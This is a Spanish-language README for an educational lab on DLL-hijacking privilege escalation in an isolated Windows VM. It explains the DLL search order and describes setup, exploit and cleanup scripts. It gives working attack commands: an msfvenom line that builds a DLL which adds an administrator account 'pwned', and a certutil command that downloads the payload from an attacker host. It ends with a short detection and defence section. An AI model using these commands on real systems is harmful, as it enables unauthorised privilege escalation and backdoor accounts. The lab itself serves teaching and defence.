# Laboratorio — DLL Hijacking (escalada de privilegios)

PoC de escalada por **secuestro de DLL** en una VM de Windows **aislada**
(Windows 10/11 o Server). Solo con fines educativos.

## Técnica
Cuando un proceso carga una DLL **por nombre** (`LoadLibrary("x.dll")`), Windows la busca en
un orden: **1) el directorio del .exe**, 2) System32, 3) Windows, 4) directorio actual, 5) PATH.

Si el proceso corre como **SYSTEM** (un servicio) y el **directorio del .exe es escribible** por un
usuario sin privilegios, ese usuario deja ahí una DLL con el nombre esperado. Al arrancar el
servicio, carga la DLL maliciosa y su `DllMain` se ejecuta **como SYSTEM**.

## Ficheros
- `setup-vulnerable.ps1` — (Admin) compila `VulnApp.exe` (hace `LoadLibrary("hijackme.dll")`),
  lo instala como servicio SYSTEM en `C:\DllSvc` y hace esa carpeta escribible por usuarios.
- `hijackme.c`           — fuente de la DLL maliciosa (payload en `DllMain`).
- `exploit.ps1`          — (lowpriv) copia `hijackme.dll` a `C:\DllSvc` y dispara el servicio.
- `cleanup.ps1`          — (Admin) elimina servicio, carpeta y usuarios.

## Compilar la DLL maliciosa (en Kali / host con compilador)
```bash
x86_64-w64-mingw32-gcc hijackme.c -shared -o hijackme.dll
# o, sin escribir C:
msfvenom -p windows/x64/exec CMD='net user pwned P@ssw0rd123! /add' -f dll -o hijackme.dll
```
Lleva `hijackme.dll` a la víctima (junto a `exploit.ps1`), p. ej.:
```cmd
certutil -urlcache -f http://<KALI>/hijackme.dll hijackme.dll
```

## Flujo
1. (Admin)  `setup-vulnerable.ps1`
2. Compila `hijackme.dll` y déjala junto a `exploit.ps1`.
3. (lowpriv) `exploit.ps1`  → usuario `pwned` / `P@ssw0rd123!` en administradores.
4. (Admin)  `cleanup.ps1`

> Nota: la app es un proceso de consola, no un servicio real; dará error 1053 al arrancar, pero
> la DLL se carga (y el payload se ejecuta) antes de que el SCM lo cierre.

## Detección / defensa
- winPEAS / PrivescCheck / Process Monitor (filtro: `Result is NAME NOT FOUND`, ruta `.dll`).
- ACLs correctas en los directorios de aplicaciones; firmar y validar DLLs; instalar en rutas
  no escribibles por usuarios.
